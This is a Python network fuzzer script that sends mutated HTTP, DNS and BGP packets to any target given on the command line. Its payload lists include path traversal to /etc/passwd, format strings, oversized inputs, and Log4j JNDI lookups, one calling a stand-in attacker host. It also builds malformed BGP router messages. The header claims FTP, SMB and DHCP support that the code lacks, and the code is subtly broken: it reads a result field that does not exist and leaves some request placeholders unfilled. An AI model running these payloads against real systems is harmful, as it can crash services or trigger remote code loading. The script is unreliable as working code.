#!/usr/bin/env python3
# ============================================================
# ABJSEC Protocol Fuzzer — HTTP, FTP, SMB, DNS, DHCP, BGP
# ============================================================
import socket
import struct
import random
import sys
import time
import argparse
from typing import List, Tuple, Optional
from dataclasses import dataclass

@dataclass
class FuzzResult:
    protocol: str
    target: str
    port: int
    total_sent: int
    crashes: int
    exceptions: int

class BaseFuzzer:
    def __init__(self, target: str, port: int, timeout: int = 5):
        self.target = target
        self.port = port
        self.timeout = timeout
        self.crashes = 0
        self.total = 0
        self.exceptions = 0
    
    def send_payload(self, payload: bytes) -> bool:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(self.timeout)
            sock.connect((self.target, self.port))
            sock.send(payload)
            
            try:
                response = sock.recv(4096)
                if len(response) == 0:
                    self.crashes += 1
                    return False
            except socket.timeout:
                pass  # No response, might be OK
            
            sock.close()
            self.total += 1
            return True
            
        except ConnectionRefusedError:
            self.crashes += 1
            return False
        except Exception as e:
            self.exceptions += 1
            return False
    
    def mutate(self, base: bytes, mutation_type: str = "random") -> bytes:
        if mutation_type == "random":
            # Random bit flip
            pos = random.randint(0, len(base) - 1)
            bit = 1 << random.randint(0, 7)
            return base[:pos] + bytes([base[pos] ^ bit]) + base[pos+1:]
        
        elif mutation_type == "block":
            # Replace block with random data
            start = random.randint(0, len(base) - 2)
            end = random.randint(start + 1, min(start + 32, len(base)))
            return base[:start] + bytes([random.randint(0, 255) for _ in range(end - start)]) + base[end:]
        
        elif mutation_type == "insert":
            # Insert random byte sequence
            pos = random.randint(0, len(base))
            return base[:pos] + bytes([random.randint(0, 255) for _ in range(4)]) + base[pos:]
        
        elif mutation_type == "delete":
            # Delete byte sequence
            if len(base) < 4: return base
            start = random.randint(0, len(base) - 2)
            end = random.randint(start + 1, min(start + 8, len(base)))
            return base[:start] + base[end:]
        
        elif mutation_type == "repeat":
            # Repeat a block
            if len(base) < 2: return base
            start = random.randint(0, len(base) - 2)
            block = base[start:start+2]
            return base + block * 100  # Amplification
        
        return base

class HTTPFuzzer(BaseFuzzer):
    def __init__(self, target: str, port: int = 80):
        super().__init__(target, port)
        self.templates = [
            b"GET /{} HTTP/1.1\r\nHost: {}\r\n\r\n",
            b"POST /{} HTTP/1.1\r\nHost: {}\r\nContent-Length: {}\r\n\r\n{}",
            b"PUT /{} HTTP/1.1\r\nHost: {}\r\nContent-Length: {}\r\n\r\n{}",
            b"OPTIONS /{} HTTP/1.1\r\nHost: {}\r\n\r\n",
            b"TRACE /{} HTTP/1.1\r\nHost: {}\r\n\r\n",
        ]
        
        self.paths = [
            "/", "/admin", "/login", "/api", "/api/v1/users",
            "/../../etc/passwd", "/%00", "/%u0000",
            "/" + "A" * 10000,  # Long URL
            "/" + "\x00" * 100,  # Null bytes
            "/" + "%s" * 50,     # Format string
            "/${jndi:ldap://attacker.com/a}",  # Log4j
        ]
    
    def fuzz(self, iterations: int = 1000):
        print(f"[*] HTTP Fuzzing {self.target}:{self.port}")
        
        for i in range(iterations):
            template = random.choice(self.templates)
            path = random.choice(self.paths)
            
            if b"{}" in template:
                # Simple path fuzzing
                payload = template.replace(b"{}", path.encode(), 1)
                payload = payload.replace(b"{}", self.target.encode(), 1)
                
                # Add fuzzed headers
                if random.random() < 0.3:
                    fuzz_header = f"X-Fuzz: {'A' * random.randint(1, 1000)}\r\n"
                    payload = payload[:-4] + fuzz_header.encode() + b"\r\n"
                
                # Mutate payload
                if random.random() < 0.2:
                    payload = self.mutate(payload, random.choice(["random", "block", "insert", "delete"]))
                
                self.send_payload(payload)
            
            if i % 100 == 0:
                print(f"  [{i}/{iterations}] sent...")
        
        return FuzzResult("HTTP", self.target, self.port, self.total, self.crashes, self.exceptions)

class DNSFuzzer(BaseFuzzer):
    def __init__(self, target: str, port: int = 53):
        super().__init__(target, port)
    
    def build_dns_query(self, domain: str, qtype: int = 1) -> bytes:
        """Build a malformed DNS query"""
        tid = random.randint(0, 65535)
        flags = 0x0100  # Standard query
        
        # Header
        header = struct.pack('!HHHHHH', tid, flags, 1, 0, 0, 0)
        
        # Question
        question = b''
        for part in domain.split('.'):
            question += bytes([len(part)]) + part.encode()
        question += b'\x00'
        question += struct.pack('!HH', qtype, 1)  # QTYPE, QCLASS
        
        return header + question
    
    def fuzz(self, iterations: int = 500):
        print(f"[*] DNS Fuzzing {self.target}:{self.port}")
        
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(self.timeout)
        
        domains = [
            "example.com", "test.com", "a" * 63 + ".com",
            "." * 100, "\x00" * 100, "%s" * 50,
            "${jndi:ldap://x}"  # Log4j
        ]
        
        for i in range(iterations):
            domain = random.choice(domains)
            qtype = random.choice([1, 2, 5, 6, 15, 16, 28, 33, 255, 65535])
            
            query = self.build_dns_query(domain, qtype)
            
            # Mutate
            if random.random() < 0.3:
                query = self.mutate(query, random.choice(["random", "block", "insert", "delete", "repeat"]))
            
            try:
                sock.sendto(query, (self.target, self.port))
                self.total += 1
                
                try:
                    response, _ = sock.recvfrom(4096)
                except socket.timeout:
                    pass
                    
            except Exception as e:
                self.exceptions += 1
            
            if i % 100 == 0:
                print(f"  [{i}/{iterations}] sent...")
        
        sock.close()
        return FuzzResult("DNS", self.target, self.port, self.total, self.crashes, self.exceptions)

class BGPPacket:
    """BGP packet builder"""
    
    @staticmethod
    def build_open(my_as: int = 65001, hold_time: int = 180, bgp_id: str = "10.0.0.1") -> bytes:
        marker = b'\xff' * 16
        length = 29  # Minimum OPEN
        version = 4
        my_as_bytes = struct.pack('!H', my_as)
        hold_time_bytes = struct.pack('!H', hold_time)
        bgp_id_bytes = socket.inet_aton(bgp_id)
        opt_param_len = 0
        
        return marker + struct.pack('!H', length) + bytes([version]) + my_as_bytes + \
               hold_time_bytes + bgp_id_bytes + bytes([opt_param_len])
    
    @staticmethod
    def build_update(withdrawn: list = None, path_attr: dict = None, nlri: list = None) -> bytes:
        marker = b'\xff' * 16
        
        withdrawn_bytes = b''
        for prefix in (withdrawn or []):
            withdrawn_bytes += bytes([prefix[0]]) + socket.inet_aton(prefix[1])
        
        # Path attributes
        attr_bytes = b''
        if path_attr:
            # AS_PATH
            if 'as_path' in path_attr:
                as_path = path_attr['as_path']
                attr_bytes += b'\x40\x02'  # Flags + Type
                as_path_data = bytes([len(as_path) * 2])  # 2 bytes per AS
                for asn in as_path:
                    as_path_data += struct.pack('!H', asn)
                attr_bytes += bytes([len(as_path_data)]) + as_path_data
            
            # NEXT_HOP
            if 'next_hop' in path_attr:
                nh = socket.inet_aton(path_attr['next_hop'])
                attr_bytes += b'\x40\x03\x04' + nh
            
            # ORIGIN
            attr_bytes += b'\x40\x01\x01\x00'  # IGP
        
        # NLRI
        nlri_bytes = b''
        for prefix in (nlri or []):
            nlri_bytes += bytes([prefix[0]]) + socket.inet_aton(prefix[1])
        
        # Total length
        total_len = 16 + 2 + 2 + len(withdrawn_bytes) + 2 + len(attr_bytes) + len(nlri_bytes)
        
        return marker + struct.pack('!H', total_len) + \
               struct.pack('!H', len(withdrawn_bytes)) + withdrawn_bytes + \
               struct.pack('!H', len(attr_bytes)) + attr_bytes + nlri_bytes

class BGPFuzzer(BaseFuzzer):
    def __init__(self, target: str, port: int = 179):
        super().__init__(target, port)
    
    def fuzz(self, iterations: int = 300):
        print(f"[*] BGP Fuzzing {self.target}:{self.port}")
        
        for i in range(iterations):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(10)
                sock.connect((self.target, self.port))
                
                # Send BGP OPEN
                open_pkt = BGPPacket.build_open(
                    random.choice([65001, 65002, 1, 23456, 65535, 0]),
                    random.choice([0, 1, 65535, 180, 120]),
                    f"{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"
                )
                
                if random.random() < 0.3:
                    open_pkt = self.mutate(open_pkt)
                
                sock.send(open_pkt)
                
                try:
                    resp = sock.recv(4096)
                except socket.timeout:
                    pass
                
                # Send BGP UPDATE with malformed data
                if random.random() < 0.5:
                    update = BGPPacket.build_update(
                        withdrawn=[(random.randint(0, 32), f"{random.randint(0,255)}.{random.randint(0,255)}.0.0")],
                        path_attr={
                            'as_path': [random.randint(0, 65535) for _ in range(random.randint(1, 10))],
                            'next_hop': f"{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"
                        },
                        nlri=[(random.randint(0, 32), f"{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}.0")]
                    )
                    
                    if random.random() < 0.4:
                        # Send malformed update
                        update = self.mutate(update, random.choice(["block", "repeat"]))
                    
                    sock.send(update)
                    
                    try:
                        resp = sock.recv(4096)
                    except:
                        pass
                
                sock.close()
                self.total += 1
                
            except Exception as e:
                self.exceptions += 1
            
            if i % 50 == 0:
                print(f"  [{i}/{iterations}] BGP connections...")
        
        return FuzzResult("BGP", self.target, self.port, self.total, self.crashes, self.exceptions)

# ─── Main Fuzzer ───
def main():
    parser = argparse.ArgumentParser(description="ABJSEC Protocol Fuzzer")
    parser.add_argument('--protocol', choices=['http', 'dns', 'bgp', 'all'], required=True)
    parser.add_argument('--target', required=True, help='Target IP/hostname')
    parser.add_argument('--port', type=int, help='Target port')
    parser.add_argument('--iterations', type=int, default=500, help='Fuzz iterations')
    
    args = parser.parse_args()
    
    protocols = ['http', 'dns', 'bgp'] if args.protocol == 'all' else [args.protocol]
    
    for proto in protocols:
        if proto == 'http':
            fuzzer = HTTPFuzzer(args.target, args.port or 80)
        elif proto == 'dns':
            fuzzer = DNSFuzzer(args.target, args.port or 53)
        elif proto == 'bgp':
            fuzzer = BGPFuzzer(args.target, args.port or 179)
        
        result = fuzzer.fuzz(args.iterations)
        print(f"\n[+] {proto.upper()} Fuzz Results:")
        print(f"    Total: {result.total}, Crashes: {result.crashes}, Exceptions: {result.exceptions}")
        print()

if __name__ == "__main__":
    main()